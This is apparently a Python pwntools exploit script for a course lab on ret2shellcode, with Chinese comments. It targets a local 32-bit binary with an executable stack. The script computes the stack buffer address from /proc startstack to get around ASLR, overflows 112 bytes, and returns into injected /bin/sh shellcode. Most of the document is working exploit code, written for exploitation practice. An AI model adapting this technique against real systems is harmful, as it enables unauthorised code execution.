#!/usr/bin/env python3
"""实验 02 ret2shellcode 利用脚本。

目标: experiments/02_ret2shellcode/ret2shellcode
      ELF32 i386, No PIE, Partial RELRO, No canary, GNU_STACK = RWE。

课件思路: strncpy(buf2, buf, 100) 会把输入复制到 0x0804a080 (buf2), 再把
main 的返回地址覆盖成 buf2。这条路线依赖内核的 READ_IMPLIES_EXEC 兼容
行为（数据页随可读而可执行）。本机内核 6.6 对 PT_GNU_STACK == RWX 的
样本按 exec-stack 处理, 不置位该标志: 运行时 .bss 映射为 rw-p, 跳到
buf2 会 SIGSEGV。证据见 evidence/02_ret2shellcode_buf2.txt。

本机可行路线: 栈本身是 RWX（GNU_STACK RWE, 运行时 [stack] 为 rwxp）。
把 shellcode 放在 main 的栈缓冲区 buf 开头, 用 112 字节覆盖到返回地址,
再把返回地址覆盖为 buf 的地址。

buf 地址的获取: main 的调用链固定, 因此 buf 到进程启动时栈指针的距离是
常数。程序停下等待 gets 输入时, 从 /proc/<pid>/stat 第 28 个字段读出
startstack, 即可算出 buf = startstack - 0x124。该值在 ASLR 打开时同样
成立, 所以脚本默认不依赖关闭 ASLR; 关闭 ASLR 时它退化为固定地址
0xffffd2dc（0xffffd400 - 0x124）。

运行环境: WSL2 Ubuntu 24.04, glibc 2.39, pwntools 4.15.1。
运行方式: python3 exp2.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'i386'
context.log_level = 'info'

BINARY = './ret2shellcode'

# gdb 实测: buf 到 main 保存的返回地址的偏移。
OFFSET = 0x70  # 112

# 实测: 进程启动栈指针 startstack 到 buf 的距离。
STARTSTACK_TO_BUF = 0x124


def read_startstack(pid):
    """读取 /proc/<pid>/stat 的 startstack 字段（第 28 项）。"""
    with open(f'/proc/{pid}/stat') as fh:
        return int(fh.read().split()[27])


def exploit(p):
    """对已启动的进程 p 完成 ret2shellcode, 返回覆盖用的 buf 地址。"""
    # puts("No system for you this time !!!") 之后程序停在 gets。
    p.recvuntil(b'No system for you this time !!!')

    startstack = read_startstack(p.pid)
    buf = startstack - STARTSTACK_TO_BUF
    log.info(f'startstack = {startstack:#x}, buf = {buf:#x}')

    shellcode = asm(shellcraft.sh())
    log.info(f'shellcode = {len(shellcode)} bytes')

    payload = shellcode.ljust(OFFSET, b'A') + p32(buf)
    assert len(payload) == OFFSET + 4
    p.sendline(payload)
    return buf


def main():
    p = process(BINARY)
    exploit(p)
    # main 的 leave; ret 返回到栈上的 shellcode, 得到 /bin/sh。
    p.interactive()


if __name__ == '__main__':
    main()
